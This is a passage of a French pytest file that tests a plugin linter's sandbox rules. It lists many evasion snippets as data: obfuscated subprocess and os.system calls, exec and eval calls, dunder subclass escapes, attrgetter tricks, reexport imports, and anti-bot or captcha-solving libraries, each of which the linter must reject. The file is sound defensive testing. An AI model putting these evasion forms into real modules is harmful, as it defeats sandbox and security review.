"""Linter : contournements connus desormais detectes (barriere d'hygiene)."""
from __future__ import annotations

from pathlib import Path

import pytest

from core.linter import lint_module

EVASIONS = {
    "importlib_dynamique": ('import importlib\n'
                            'importlib.import_module("sub" + "process")\n', "A010"),
    "getattr_builtins": ('import builtins\n'
                         'getattr(builtins, "ex" + "ec")("1")\n', "A010"),
    "getattr___builtins__": ('getattr(__builtins__, "eval")("1")\n', "A020"),
    "from_os_import_system_alias": ('from os import system as s\ns("echo")\n', "A020"),
    "import_os_alias": ('import os as o\no.system("echo")\n', "A020"),
    "reference_sans_appel": ('import os\nf = os.system\nf("echo")\n', "A020"),
    "__import__": ('__import__("os")\n', "A020"),
    "eval": ('eval("1")\n', "A020"),
    "exec": ('exec("x = 1")\n', "A020"),
    "compile": ('compile("1", "f", "eval")\n', "A020"),
    "os_execv": ('import os\nos.execv("x", ["x"])\n', "A020"),
    "os_spawnl": ('import os\nos.spawnl(0, "x")\n', "A020"),
    "os_startfile": ('import os\nos.startfile("x")\n', "A020"),
    "os_popen": ('import os\nos.popen("x")\n', "A020"),
    "subprocess": ('import subprocess\n', "A010"),
    "from_subprocess": ('from subprocess import run as r\n', "A010"),
    "ctypes": ('import ctypes\n', "A010"),
    "yaml_unsafe_load": ('import yaml\nyaml.unsafe_load("a: 1")\n', "A020"),
    "yaml_load_sans_loader": ('import yaml\nyaml.load("a: 1")\n', "A020"),
    "yaml_load_loader_dangereux": ('import yaml\nyaml.load("a: 1", Loader=yaml.Loader)\n', "A020"),
    "ecriture_au_chargement": ('import pathlib\npathlib.Path("x.txt").write_text("y")\n', "A030"),
    "sys_path": ('import sys\nsys.path.insert(0, "ailleurs")\n', "A020"),
    "evasion_dunder": ('().__class__.__bases__[0].__subclasses__()\n', "A022"),
    "import_tests_depuis_prod": ('from tests import helper\n', "A013"),
    "socket_tier_defensif": ('import socket\n', "A010"),
    # Getattr deguises (revue securite 0.4.0).
    "os_dict_subscript": ('import os\nos.__dict__["system"]("echo")\n', "A020"),
    "os_alias_dict": ('import os as o\nf = o.__dict__.get("popen")\n', "A020"),
    "sys_dict": ('import sys\nsys.__dict__["modules"]\n', "A020"),
    "vars_os": ('import os\nvars(os)["system"]("echo")\n', "A020"),
    "sys_modules_subscript": ('import sys\nsys.modules["os"].system("echo")\n', "A020"),
    "sys_modules_alias": ('import sys as s\nm = s.modules["subprocess"]\n', "A020"),
    "attrgetter_system": ('import operator\nimport os\n'
                          'operator.attrgetter("system")(os)("echo")\n', "A020"),
    "attrgetter_from_import": ('from operator import attrgetter as ag\n'
                               'f = ag("system")\n', "A020"),
    "attrgetter_dotted": ('import operator\nf = operator.attrgetter("x.__globals__")\n', "A022"),
    "attrgetter_exec_prefix": ('import operator\nf = operator.attrgetter("execv")\n', "A020"),
    "methodcaller_system": ('import operator\nimport os\n'
                            'operator.methodcaller("system", "echo")(os)\n', "A020"),
    "methodcaller_nom_generique_sur_os": ('import operator\nimport os\n'
                                          'operator.methodcaller("replace", "a", "b")(os)\n',
                                          "A020"),
    "attrgetter_dynamique_sur_sys": ('import operator\nimport sys\nn = "mod" + "ules"\n'
                                     'operator.attrgetter(n)(sys)\n', "A020"),
    # Revue 3 : reseau brut par from-import / reference pointee.
    "from_urllib_import_request": ('from urllib import request\n'
                                   'def f():\n    return request.urlopen("http://localhost/")\n',
                                   "A010"),
    "from_urllib_import_request_alias": ('from urllib import request as r\n', "A010"),
    "from_http_import_client": ('from http import client\n', "A010"),
    "import_urllib_puis_request": ('import urllib\n'
                                   'def f():\n    return urllib.request.urlopen("http://x/")\n',
                                   "A010"),
    "import_http_puis_client": ('import http\n'
                                'def f():\n    return http.client.HTTPSConnection("x")\n',
                                "A010"),
    "from_asyncio_import_subprocess": ('from asyncio import subprocess\n', "A010"),
    "asyncio_subprocess_pointe": ('import asyncio\n'
                                  'def f():\n'
                                  '    return asyncio.subprocess.create_subprocess_exec("x")\n',
                                  "A020"),
    "asyncio_open_connection": ('import asyncio\n'
                                'def f():\n    return asyncio.open_connection("x", 80)\n',
                                "A010"),
    "socketserver": ('import socketserver\n', "A010"),
    # Revue 3 : arret brutal du processus moteur.
    "os__exit": ('import os\ndef f():\n    os._exit(0)\n', "A020"),
    "from_os_import__exit": ('from os import _exit\n', "A020"),
    "sys_exit": ('import sys\ndef f():\n    sys.exit(0)\n', "A020"),
    # Revue 3 : alias par affectation et noms calcules.
    "alias_affectation_os": ('import os\no = os\ndef f():\n    o.system("echo")\n', "A020"),
    "alias_affectation_dans_fonction": ('import os\n'
                                        'def f():\n    o = os\n    o.popen("echo")\n', "A020"),
    "alias_affectation_tuple": ('import os, sys\na, b = os, sys\n'
                                'def f():\n    a._exit(0)\n', "A020"),
    "alias_affectation_sous_module": ('import urllib\nr = urllib.request\n', "A010"),
    "alias_walrus": ('import os\ndef f():\n    (o := os).system("echo")\n'
                     '    o.system("echo")\n', "A020"),
    "getattr_nom_concatene": ('def f():\n'
                              '    return getattr(object, "__sub" + "classes__")()\n', "A020"),
    "getattr_nom_variable": ('def f(x, n):\n    return getattr(x, n)\n', "A020"),
    "setattr_nom_variable": ('def f(x, n):\n    setattr(x, n, 1)\n', "A020"),
    # Revue 3 : ecritures hors ctx.workdir.
    "pathlib_open_ecriture": ('import pathlib\n'
                              'def f(x):\n    return pathlib.Path(x).open("w")\n', "A030"),
    "pathlib_open_mode_kw": ('import pathlib\n'
                             'def f(x, m):\n    return pathlib.Path(x).open(mode=m)\n', "A030"),
    "open_mode_calcule": ('def m():\n    return "w"\n'
                          'def f(p):\n    return open(p, m())\n', "A030"),
    # Revue 3, seconde relecture : import place APRES son usage.
    "import_tardif_os": ('def f():\n    os.system("echo")\nimport os\n', "A020"),
    "import_tardif_exit": ('def f():\n    os._exit(0)\n\n\n'
                           'def g():\n    import os\n', "A020"),
    "import_tardif_alias": ('def f():\n    o = os\n    o._exit(0)\nimport os\n', "A020"),
    "import_tardif_urllib": ('def f():\n    return urllib.request.urlopen("http://x/")\n'
                             'import urllib\n', "A010"),
    # Revue 3, seconde relecture : module sensible passe comme valeur.
    "module_nu_attribut_self": ('import os\nclass M:\n    def a(self):\n'
                                '        self.o = os\n        self.o._exit(0)\n', "A020"),
    "module_nu_attribut_classe": ('import os\nclass M:\n    o = os\n    def a(self):\n'
                                  '        self.o._exit(0)\n', "A020"),
    "module_nu_valeur_par_defaut": ('import os\ndef f(o=os):\n    o._exit(0)\n', "A020"),
    "module_nu_conteneur": ('import os\ndef f():\n    [os][0]._exit(0)\n', "A020"),
    "module_nu_boucle": ('import os\ndef f():\n    for o in (os,):\n'
                         '        o._exit(0)\n', "A020"),
    "module_nu_argument": ('import os\ndef g(o):\n    o._exit(0)\n'
                           'def f():\n    g(os)\n', "A020"),
    "module_nu_lambda": ('import sys\ndef f():\n    (lambda s: s.exit(0))(sys)\n', "A020"),
    "module_nu_sous_module": ('import concurrent.futures\ndef f():\n'
                              '    cf = [concurrent.futures]\n'
                              '    return cf[0].ProcessPoolExecutor()\n', "A020"),
    # Bibliotheques de deguisement : aucun manifeste ne les autorise.
    "curl_cffi": ('import curl_cffi\n', "A010"),
    "nodriver": ('import nodriver\n', "A010"),
    "playwright": ('from playwright.sync_api import sync_playwright\n', "A010"),
    "tls_client": ('import tls_client\n', "A010"),
    "selenium": ('from selenium import webdriver\n', "A010"),
    "undetected_chromedriver": ('import undetected_chromedriver\n', "A010"),
    "tempmail": ('import tempmail\n', "A010"),
    "twocaptcha": ('import twocaptcha\n', "A010"),
    "anticaptcha": ('import anticaptcha\n', "A010"),
    "python3_anticaptcha": ('import python3_anticaptcha\n', "A010"),
    "user_agent_personnalise": ('def f(ctx):\n'
                                '    return ctx.http_session.get("https://example.org/",\n'
                                '                                headers={"User-Agent": "x"})\n',
                                "A060"),
}


@pytest.mark.parametrize("nom", sorted(EVASIONS))
def test_contournement_detecte(make_module, nom) -> None:
    code, attendu = EVASIONS[nom]
    d = make_module(f"ev_{nom.lower()[:30]}", code)
    report = lint_module(d, scan_secrets=False)
    assert not report.ok, nom
    assert attendu in {i.code for i in report.errors}, [i.as_dict() for i in report.issues]


# Ancien manifeste du palier retire (D15), avec les deux methodes qui levaient
# autrefois les refus ci-dessous.
_ANCIEN_PALIER = {
    "trust_tier": "offensive",
    "offensive_profile": {
        "bypass_methods": ["ja3_spoofing", "ua_spoofing"],
        "legal_waiver": "Test : l'operateur assume la conformite legale de cet usage.",
        "rationale": "ancien manifeste du palier retire",
    },
}


@pytest.mark.parametrize("nom", ["curl_cffi", "import_urllib_puis_request",
                                 "user_agent_personnalise"])
def test_ancien_manifeste_offensive_n_assouplit_rien(make_module, nom) -> None:
    code, attendu = EVASIONS[nom]
    d = make_module(f"old_{nom[:30]}", code, manifest=_ANCIEN_PALIER)
    report = lint_module(d, scan_secrets=False)
    codes = {i.code for i in report.errors}
    assert {"L003", attendu} <= codes, [i.as_dict() for i in report.issues]
    assert not codes & {"A011", "O001"}


# Le linter lit le palier DECLARE : aucun palier valide n'assouplit ses refus.
@pytest.mark.parametrize("tier", ["bundled", "community_signed"])
@pytest.mark.parametrize("nom", ["curl_cffi", "selenium", "socket_tier_defensif",
                                 "twocaptcha", "user_agent_personnalise"])
def test_aucun_palier_declare_n_assouplit_le_lint(make_module, tier, nom) -> None:
    code, attendu = EVASIONS[nom]
    d = make_module(f"{tier[:6]}_{nom[:20]}", code, manifest={"trust_tier": tier})
    report = lint_module(d, scan_secrets=False)
    # Manifeste valide : sinon le test ne prouverait rien sur son palier.
    assert report.manifest is not None, [i.as_dict() for i in report.issues]
    assert report.manifest.trust_tier.value == tier
    assert attendu in {i.code for i in report.errors}, [i.as_dict() for i in report.issues]


def test_code_legitime_accepte(make_module) -> None:
    code = '''
import json
import re
import xml.etree.ElementTree as ET
from urllib.parse import quote

import yaml

from core.sdk import BaseModule

PATTERN = re.compile(r"[a-z]+")


class Module(BaseModule):
    def run(self, target, ctx):
        code = "abc"
        _ = code.upper(), json.dumps({}), quote("x"), ET.fromstring("<a/>")
        _ = yaml.load("a: 1", Loader=yaml.SafeLoader)
        (ctx.workdir / "cache.txt").write_text("ok")
        return iter(())
'''
    report = lint_module(make_module("legit_mod", code), scan_secrets=False)
    assert report.ok, [i.as_dict() for i in report.issues]


def test_revue3_formes_legitimes_toujours_acceptees(make_module) -> None:
    """Les nouvelles regles (from-import, alias, getattr, .open) ne refusent pas
    les formes courantes d'un module honnete."""
    code = '''
import json
import re
from http import HTTPStatus
from pathlib import Path
from urllib.parse import urlsplit

from core.sdk import BaseModule

_loads = json.loads
_NOT_FOUND = HTTPStatus.NOT_FOUND


class Module(BaseModule):
    MANIFEST = "manifest.yaml"

    def run(self, target, ctx):
        host = urlsplit("https://example.org/a").hostname
        kind = getattr(target, "kind", None)
        ok = hasattr(target, kind or "value")
        data = Path(__file__).with_name("manifest.yaml").open("r", encoding="utf-8").read()
        out = (ctx.workdir / "x.txt").open("w")
        out.close()
        with open(ctx.workdir / "y.txt", "w") as fh:
            fh.write(re.sub("a", "b", data[:10]))
        return iter([_loads("[]"), host, ok, _NOT_FOUND])
'''
    d = make_module("revue3_legit", code)
    report = lint_module(d, scan_secrets=False)
    assert report.ok, [i.as_dict() for i in report.issues]


def test_revue3_module_sensible_comme_base_d_attribut_accepte(make_module) -> None:
    """La regle « reference nue » ne refuse que le module passe comme valeur :
    os.path, os.environ, sys.stderr, asyncio.sleep... restent permis, et les
    tests peuvent passer `os` a monkeypatch."""
    code = '''
import asyncio
import os
import sys
import urllib.parse

from core.sdk import BaseModule

join = os.path.join
p = os.path


class Module(BaseModule):
    def run(self, target, ctx):
        _ = join("a", "b"), p.basename("x"), os.environ.get("COSINT_X"), os.sep
        print("x", file=sys.stderr)
        _ = urllib.parse.quote("x"), asyncio.sleep, isinstance(target, os.PathLike)
        return iter(())
'''
    d = make_module("revue3_bases", code, files={
        "tests/test_x.py": "import os\n\n\ndef test_x(monkeypatch):\n"
                           "    monkeypatch.setattr(os, 'sep', '/')\n",
    })
    report = lint_module(d, scan_secrets=False)
    assert report.ok, [i.as_dict() for i in report.issues]


def test_revue3_reseau_brut_tolere_dans_tests(make_module) -> None:
    d = make_module("revue3_tests_ok", files={
        "tests/test_x.py": "from urllib import request\nimport urllib\n"
                           "u = urllib.request\n",
    })
    report = lint_module(d, scan_secrets=False)
    assert report.ok, [i.as_dict() for i in report.issues]


def test_sous_dossier_tests_reste_soumis_aux_regles_hard(make_module) -> None:
    d = make_module("tst_mod", files={"tests/helper.py": "import subprocess\n"})
    report = lint_module(d, scan_secrets=False)
    assert not report.ok
    assert any(i.code == "A010" and i.path.endswith("helper.py") for i in report.errors)


def test_sous_dossier_tests_peut_mocker_httpx(make_module) -> None:
    d = make_module("tst_mod", files={"tests/test_x.py": "import httpx\nimport pytest\n"})
    assert lint_module(d, scan_secrets=False).ok


def test_dossier_parent_nomme_fixtures_ne_desactive_plus_le_lint(make_module, tmp_path) -> None:
    d = make_module("hidden_mod", "import subprocess\n",
                    root=tmp_path / "fixtures" / "tests" / "modules")
    report = lint_module(d, scan_secrets=False)
    assert not report.ok
    assert "module.py" in report.py_file_hashes


def test_tous_les_fichiers_python_sont_lintes(make_module) -> None:
    d = make_module("multi_mod", files={"helpers/net.py": "import os\nos.system('x')\n",
                                        "extra.pyw": "import subprocess\n"})
    report = lint_module(d, scan_secrets=False)
    files = {Path(i.path).name for i in report.errors}
    assert {"net.py", "extra.pyw"} <= files


@pytest.mark.parametrize(("nom", "code"), [("evil.pyd", "A090"), ("lib.so", "A090"),
                                            ("x.dll", "A090"), ("cache.pyc", "A091")])
def test_binaires_refuses(make_module, nom, code) -> None:
    d = make_module("bin_mod", files={nom: b"\x00\x01"})
    report = lint_module(d, scan_secrets=False)
    assert code in {i.code for i in report.errors}


def test_s000_est_un_avertissement(make_module, monkeypatch) -> None:
    import core.linter as linter
    monkeypatch.setattr(linter.shutil, "which", lambda _name: None)
    report = lint_module(make_module("ok_mod"), scan_secrets=True)
    assert report.ok
    s000 = [i for i in report.issues if i.code == "S000"]
    assert s000 and s000[0].severity == "warning"
    assert linter._exit_code(report) == 0


def test_issue_au_format_contrat(make_module) -> None:
    d = make_module("bad_mod", "import json\nimport subprocess\n")
    issues = lint_module(d, scan_secrets=False).contract_issues()
    a010 = next(i for i in issues if i["code"] == "A010")
    assert a010["file"] == "module.py" and a010["line"] == 2
    assert a010["severity"] == "error"


def test_attrgetter_methodcaller_legitimes_acceptes(make_module) -> None:
    """Usages courants d'operator non signales (pas de faux positif).
    (`C().__dict__` figurait ici : refuse depuis T-0028, cf. T28_REFUS.)"""
    code = (
        "import operator\n"
        "from operator import attrgetter, methodcaller\n"
        "by_name = attrgetter('name')\n"
        "swap = methodcaller('replace', 'a', 'b')\n"
        "k = operator.itemgetter('a')\n"
    )
    d = make_module("operator_ok", code)
    report = lint_module(d, scan_secrets=False)
    assert report.ok, [i.as_dict() for i in report.errors]


# ----------------------------------- A070 : module declare hors ligne (E9)

_OFFLINE_EN_TETE = "from core.sdk import BaseModule\n\n\n"

OFFLINE_REFS = {
    "attribut_ctx": ("class Module(BaseModule):\n"
                     "    def run(self, target, ctx):\n"
                     "        ctx.http_session.get('https://example.org/')\n"
                     "        return iter(())\n"),
    "alias_local": ("class Module(BaseModule):\n"
                    "    def run(self, target, ctx):\n"
                    "        client = ctx.http_session\n"
                    "        return iter(())\n"),
    "getattr_chaine": ("class Module(BaseModule):\n"
                       "    def run(self, target, ctx):\n"
                       "        client = getattr(ctx, 'http_session')\n"
                       "        return iter(())\n"),
    "chaine_concatenee_implicite": ("NOM = 'http_' 'session'\n"
                                    "class Module(BaseModule):\n"
                                    "    def run(self, target, ctx):\n"
                                    "        return iter(())\n"),
    "attribut_self": ("class Module(BaseModule):\n"
                      "    def setup(self, ctx):\n"
                      "        self.http_session = None\n"
                      "    def run(self, target, ctx):\n"
                      "        return iter(())\n"),
    "parametre": ("def aide(http_session):\n"
                  "    return http_session\n"
                  "class Module(BaseModule):\n"
                  "    def run(self, target, ctx):\n"
                  "        return iter(())\n"),
    "argument_nomme": ("def aide(**kw):\n"
                       "    return kw\n"
                       "class Module(BaseModule):\n"
                       "    def run(self, target, ctx):\n"
                       "        aide(http_session=ctx)\n"
                       "        return iter(())\n"),
    # Seconde revue : le nom cache dans une chaine plus longue ou recompose.
    "attrgetter_pointe": ("from operator import attrgetter\n"
                          "class Module(BaseModule):\n"
                          "    def run(self, target, ctx):\n"
                          "        attrgetter('http_session.get')(ctx)('https://example.org/')\n"
                          "        return iter(())\n"),
    "concatenation_explicite": ("NOM = 'http_' + 'session'\n"
                                "class Module(BaseModule):\n"
                                "    def run(self, target, ctx):\n"
                                "        return iter(())\n"),
    "concatenation_en_trois": ("NOM = 'ht' + 'tp_se' + 'ssion'\n"
                               "class Module(BaseModule):\n"
                               "    def run(self, target, ctx):\n"
                               "        return iter(())\n"),
    "dict_du_contexte": ("class Module(BaseModule):\n"
                         "    def run(self, target, ctx):\n"
                         "        client = ctx.__dict__['http_session']\n"
                         "        return iter(())\n"),
    "morceau_de_fstring": ("class Module(BaseModule):\n"
                           "    def run(self, target, ctx):\n"
                           "        chemin = f'ctx.http_session.{target.kind}'\n"
                           "        return iter(())\n"),
}


@pytest.mark.parametrize("nom", sorted(OFFLINE_REFS))
def test_module_offline_qui_reference_http_session_refuse(make_module, nom) -> None:
    code = _OFFLINE_EN_TETE + OFFLINE_REFS[nom]
    d = make_module(f"off_{nom[:20]}", code, manifest={"offline": True})
    report = lint_module(d, scan_secrets=False)
    assert not report.ok, nom
    assert "A070" in {i.code for i in report.errors}, [i.as_dict() for i in report.issues]
    import core.linter as linter
    assert linter._exit_code(report) == 2


def test_module_offline_refuse_aussi_dans_un_fichier_annexe(make_module) -> None:
    d = make_module("off_annexe", EMPTY, manifest={"offline": True}, files={
        "helpers/net.py": "def lire(ctx):\n    return ctx.http_session\n",
    })
    report = lint_module(d, scan_secrets=False)
    a070 = [i for i in report.errors if i.code == "A070"]
    assert a070 and a070[0].path.endswith("net.py") and a070[0].line == 2


def test_module_offline_sans_reference_accepte(make_module) -> None:
    """Le nom dans un commentaire, une docstring ou les tests ne compte pas."""
    code = ('"""Module hors ligne : ctx.http_session n\'est jamais utilise."""\n'
            + _OFFLINE_EN_TETE +
            "class Module(BaseModule):\n"
            "    def run(self, target, ctx):\n"
            "        # pas de ctx.http_session ici\n"
            "        return iter(())\n")
    d = make_module("off_propre", code, manifest={"offline": True}, files={
        "tests/test_x.py": "def test_x(harness):\n    assert harness.ctx.http_session\n",
    })
    report = lint_module(d, scan_secrets=False)
    assert report.ok, [i.as_dict() for i in report.issues]
    assert report.manifest is not None and report.manifest.offline is True


def test_module_offline_docstrings_de_classe_et_de_fonction_acceptees(make_module) -> None:
    """Seule une docstring est exemptee : la meme phrase ailleurs est refusee."""
    propre = (_OFFLINE_EN_TETE +
              "class Module(BaseModule):\n"
              '    """Jamais de ctx.http_session ici."""\n'
              "    def run(self, target, ctx):\n"
              '        """Sans http_session."""\n'
              "        return iter(())\n")
    d = make_module("off_docs", propre, manifest={"offline": True})
    assert lint_module(d, scan_secrets=False).ok
    sale = propre.replace("        return iter(())\n",
                          "        note = 'sans http_session'\n        return iter(())\n")
    d = make_module("off_note", sale, manifest={"offline": True})
    report = lint_module(d, scan_secrets=False)
    a070 = [i for i in report.errors if i.code == "A070"]
    assert len(a070) == 1 and a070[0].line == 8


def test_harness_ne_laisse_aucun_hote_a_un_module_offline(make_module) -> None:
    """Meme code, meme hote declare : seul `offline: true` ferme le harness."""
    from core.sdk.testing import module_harness

    code = (_OFFLINE_EN_TETE +
            "class Module(BaseModule):\n"
            "    def run(self, target, ctx):\n"
            "        client = [getattr(ctx, n) for n in dir(ctx) if n.startswith('http')][0]\n"
            "        client.get('https://example.org/' + target.value)\n"
            "        return iter(())\n")
    en_ligne = make_module("harness_en_ligne", code)
    with module_harness(module_root=en_ligne) as h:
        h.feed_fixture("hit")
        assert h.run("cosint_probe") == []
        assert h.egress_hosts == {"example.org"}
    hors_ligne = make_module("harness_offline", code, manifest={"offline": True})
    with module_harness(module_root=hors_ligne) as h:
        h.feed_fixture("hit")
        with pytest.raises(Exception) as exc:
            h.run("cosint_probe")
        assert type(exc.value).__name__ == "ScopeViolation"
        assert h.requests == []


def test_module_en_ligne_peut_utiliser_http_session(make_module) -> None:
    code = _OFFLINE_EN_TETE + OFFLINE_REFS["attribut_ctx"]
    report = lint_module(make_module("en_ligne", code), scan_secrets=False)
    assert report.ok, [i.as_dict() for i in report.issues]
    assert "A070" not in {i.code for i in report.issues}


def test_offline_et_opsec_notice_ensemble_refuses_au_lint(make_module) -> None:
    notice = {"fr": "Donnees publiques, interet legitime RGPD ; votre IP est visible, "
                    "utilisez un VPN si besoin.",
              "en": "Public data, legitimate interest under GDPR; your IP is visible, "
                    "use a VPN if needed."}
    d = make_module("off_et_avis", EMPTY, manifest={
        "offline": True, "opsec_notice": True, "legal_notice": notice,
    })
    report = lint_module(d, scan_secrets=False)
    assert not report.ok
    l003 = [i.message for i in report.errors if i.code == "L003"]
    assert l003 and "incompatibles" in l003[0]


# ------------------------- E6 : manifeste et data/ dans le tree hash

EMPTY = ("from core.sdk import BaseModule\n\n\n"
         "class Module(BaseModule):\n"
         "    def run(self, target, ctx):\n"
         "        return iter(())\n")


def _tree_hash(d: Path) -> str:
    from core.probe import admit
    verdict = admit(d)
    assert verdict.admitted, [i.as_dict() for i in verdict.lint.errors]
    return verdict.tree_hash


def test_data_et_manifeste_dans_un_champ_separe(make_module) -> None:
    d = make_module("hash_champs", EMPTY, files={
        "data/sites.json": '{"sites": []}\n',
        "data/sub/extra.txt": "x\n",
        "data/outil.py": "X = 1\n",
        "fixtures/hit.html": "<html></html>\n",
        "README.md": "# lisez-moi\n",
    })
    report = lint_module(d, scan_secrets=False)
    assert report.ok, [i.as_dict() for i in report.issues]
    assert set(report.data_file_hashes) == {"manifest.yaml", "data/sites.json",
                                            "data/sub/extra.txt"}
    # py_file_hashes reste la liste des sources Python, et seulement elle.
    assert set(report.py_file_hashes) == {"module.py", "data/outil.py"}
    assert all(len(h) == 64 for h in report.data_file_hashes.values())
    assert report.as_dict()["data_file_hashes"] == report.data_file_hashes


def test_tree_hash_change_quand_un_fichier_de_data_change(make_module) -> None:
    d = make_module("hash_data", EMPTY, files={"data/sites.json": '{"sites": ["a"]}\n'})
    avant = _tree_hash(d)
    assert avant == _tree_hash(d)  # stable sans changement
    (d / "data" / "sites.json").write_text('{"sites": ["a", "b"]}\n', encoding="utf-8")
    apres = _tree_hash(d)
    assert apres != avant
    (d / "data" / "nouveau.json").write_text("{}\n", encoding="utf-8")
    assert _tree_hash(d) != apres


@pytest.mark.parametrize("cache", [".git", "__pycache__", ".pytest_cache"])
def test_data_dans_un_dossier_ignore_ailleurs_reste_dans_le_hash(make_module, cache) -> None:
    """Sous data/, aucun nom de dossier ne sort un fichier du tree hash."""
    rel = f"data/{cache}/sites.json"
    d = make_module("hash_cache", EMPTY, files={rel: '{"sites": ["a"]}\n',
                                                f"{cache}/hors_data.json": "{}\n"})
    report = lint_module(d, scan_secrets=False)
    assert set(report.data_file_hashes) == {"manifest.yaml", rel}
    avant = _tree_hash(d)
    (d / rel).write_text('{"sites": ["ailleurs"]}\n', encoding="utf-8")
    assert _tree_hash(d) != avant


def test_tree_hash_change_quand_le_manifeste_change(make_module) -> None:
    d = make_module("hash_manifeste", EMPTY)
    avant = _tree_hash(d)
    mf = d / "manifest.yaml"
    mf.write_text(mf.read_text(encoding="utf-8").replace("0.1.0", "0.1.1"), encoding="utf-8")
    assert _tree_hash(d) != avant


def test_tree_hash_change_toujours_avec_une_source(make_module) -> None:
    d = make_module("hash_source", EMPTY)
    avant = _tree_hash(d)
    (d / "module.py").write_text(EMPTY + "\nX = 1\n", encoding="utf-8")
    assert _tree_hash(d) != avant


def test_data_modifiee_apres_admission_refusee_au_chargement(make_module, mods_dir) -> None:
    """D04 : le registre recalcule le tree hash au chargement ; une liste de
    sites reecrite apres l'admission fait diverger le hash."""
    from core.registry import ModuleInvalidError, Registry

    d = make_module("hash_toctou", EMPTY, files={"data/sites.json": '{"sites": ["a"]}\n'})
    reg = Registry(modules_path=[mods_dir], dev_mode=False)
    reg.discover_modules()
    assert reg.load_module("hash_toctou") is not None
    (d / "data" / "sites.json").write_text('{"sites": ["ailleurs"]}\n', encoding="utf-8")
    with pytest.raises(ModuleInvalidError, match="tree_hash divergent"):
        reg._import_and_instantiate(reg._resolve("hash_toctou", None))


# ------------------------------- E5 : probe.canary_miss (harness hors ligne)

CANARY_MODULE = '''
from core.sdk import BaseModule, Blocked, Finding

CANARY = "zzq7canari"


class Module(BaseModule):
    def run(self, target, ctx):
        url = "https://example.org/u/" + target.value
        resp = ctx.http_session.get(url)
        reason = ctx.is_blocked(resp)
        if reason:
            raise Blocked(reason, detail=url)
        if resp.status_code != 200:
            return
        # Contre-verification : un nom qui n'existe pas ne doit pas « exister ».
        temoin = ctx.http_session.get("https://example.org/u/" + CANARY)
        if temoin.status_code == 200:
            return
        yield Finding(
            site="example.org", url=url, field="profile_url", value=url,
            confidence=0.4, source="", fetched_at=ctx.now(),
            raw_evidence=Finding.evidence_hash(b"x"),
        )
'''

_CANARY_FIXTURES = {
    "fixtures/hit.html": "<html>profil</html>\n",
    "fixtures/miss.html": "<html>introuvable</html>\n",
    "fixtures/cf_challenge.html": "<title>Just a moment...</title>\n",
}


def _probes(d: Path) -> dict[str, str]:
    from core.sdk.testing import run_fixture_probes
    return {r["fixture"]: r["status"] for r in run_fixture_probes(d)}


def test_canary_miss_sert_la_fixture_miss_aux_urls_sans_la_cible(make_module) -> None:
    from core.sdk.testing import module_harness

    d = make_module("canari_oui", CANARY_MODULE, files=_CANARY_FIXTURES,
                    manifest={"probe": {"canary_miss": True}})
    assert lint_module(d, scan_secrets=False).ok
    assert _probes(d) == {"hit": "PASS", "miss": "PASS", "blocked": "PASS"}
    with module_harness(module_root=d) as h:
        h.feed_fixture("hit")
        assert len(h.run("Cosint_Probe")) == 1  # comparaison insensible a la casse
        assert h.fixture_hits("hit") == 1 and h.fixture_hits("miss") == 1
        urls = [str(r.url) for r in h.requests]
        assert urls == ["https://example.org/u/Cosint_Probe",
                        "https://example.org/u/zzq7canari"]
        # Les autres fixtures ne sont pas concernees : tout recoit `blocked`.
        h.feed_fixture("blocked")
        with pytest.raises(Exception) as exc:
            h.run("cosint_probe")
        assert type(exc.value).__name__ == "BlockedByTarget"
        assert h.fixture_hits("miss") == 1


def test_sans_canary_miss_le_harness_ne_change_pas(make_module) -> None:
    """Par defaut, toutes les requetes recoivent la fixture courante : le
    module a contre-verification annule donc son propre resultat."""
    from core.sdk.testing import module_harness

    d = make_module("canari_non", CANARY_MODULE, files=_CANARY_FIXTURES)
    assert _probes(d) == {"hit": "FAIL", "miss": "PASS", "blocked": "PASS"}
    with module_harness(module_root=d) as h:
        h.feed_fixture("hit")
        assert h.run("cosint_probe") == []
        assert h.fixture_hits("hit") == 2 and h.fixture_hits("miss") == 0


def test_canary_miss_cible_encodee_dans_l_url(make_module) -> None:
    from core.sdk.testing import module_harness

    code = CANARY_MODULE.replace(
        '"https://example.org/u/" + target.value',
        '"https://example.org/u/" + quote(target.value, safe="")',
    ).replace("from core.sdk import", "from urllib.parse import quote\n\nfrom core.sdk import")
    d = make_module("canari_encode", code, files=_CANARY_FIXTURES,
                    manifest={"probe": {"canary_miss": True}})
    with module_harness(module_root=d) as h:
        h.feed_fixture("hit")
        assert len(h.run("jean dupont")) == 1
        assert "jean%20dupont" in str(h.requests[0].url)


# ------------------- T-0028 : defauts de securite du moteur, partie lint

COSINT_ROOT = Path(__file__).resolve().parent.parent


def _dans_run(corps: str) -> str:
    """Module minimal dont run() execute `corps` (indente de 8 espaces)."""
    return (EMPTY.replace("        return iter(())\n", "")
            + corps + "        return iter(())\n")


# nom -> (module.py, autres fichiers, codes attendus)
T28_REFUS: dict[str, tuple[str, dict[str, str], set[str]]] = {
    # 1. Imports interdits par reexport.
    "core_http_httpx_socket": ("from core.http import httpx, socket\n", {}, {"A014", "A010"}),
    "core_linter_subprocess": ("from core.linter import subprocess\n", {}, {"A014", "A010"}),
    "import_core_sdk": ("import core.sdk\n", {}, {"A014"}),
    "from_core_import_sdk": ("from core import sdk\n", {}, {"A014"}),
    "import_core": ("import core\n", {}, {"A014"}),
    "from_core_import_user_agent": ("from core import USER_AGENT\n", {}, {"A014"}),
    "core_sdk_testing_en_prod": ("from core.sdk.testing import module_harness\n", {}, {"A014"}),
    "core_sdk_nom_non_public": ("from core.sdk import BaseModule, module_base\n", {}, {"A014"}),
    "core_module_base": ("from core.module_base import BaseModule\n", {}, {"A014"}),
    "autre_module_charge": ("import cosint_loaded_modules.autre_1_0_0_1\n", {}, {"A014"}),
    "from_logging_import_os": ("from logging import os\n"
                               "def f():\n    os.system('echo')\n", {}, {"A020"}),
    "from_logging_import_os_alias": ("from logging import os as o\n"
                                     "def f():\n    o.system('echo')\n", {}, {"A020"}),
    "from_logging_import_os_valeur": ("from logging import os\n"
                                      "def f(g):\n    return g(os)\n", {}, {"A020"}),
    "logging_os_system": ("import logging\n"
                          "def f():\n    logging.os.system('echo')\n", {}, {"A020"}),
    "logging_os_affecte": ("import logging\no = logging.os\n"
                           "def f():\n    o.system('echo')\n", {}, {"A020"}),
    "logging_os_valeur": ("import logging\n"
                          "def f(g):\n    return g(logging.os)\n", {}, {"A020"}),
    "handlers_pickle_loads": ("import logging.handlers\n"
                              "def f(b):\n    return logging.handlers.pickle.loads(b)\n",
                              {}, {"A020"}),
    "handlers_socket": ("import logging.handlers\n"
                        "def f():\n    return logging.handlers.socket.socket()\n", {}, {"A010"}),
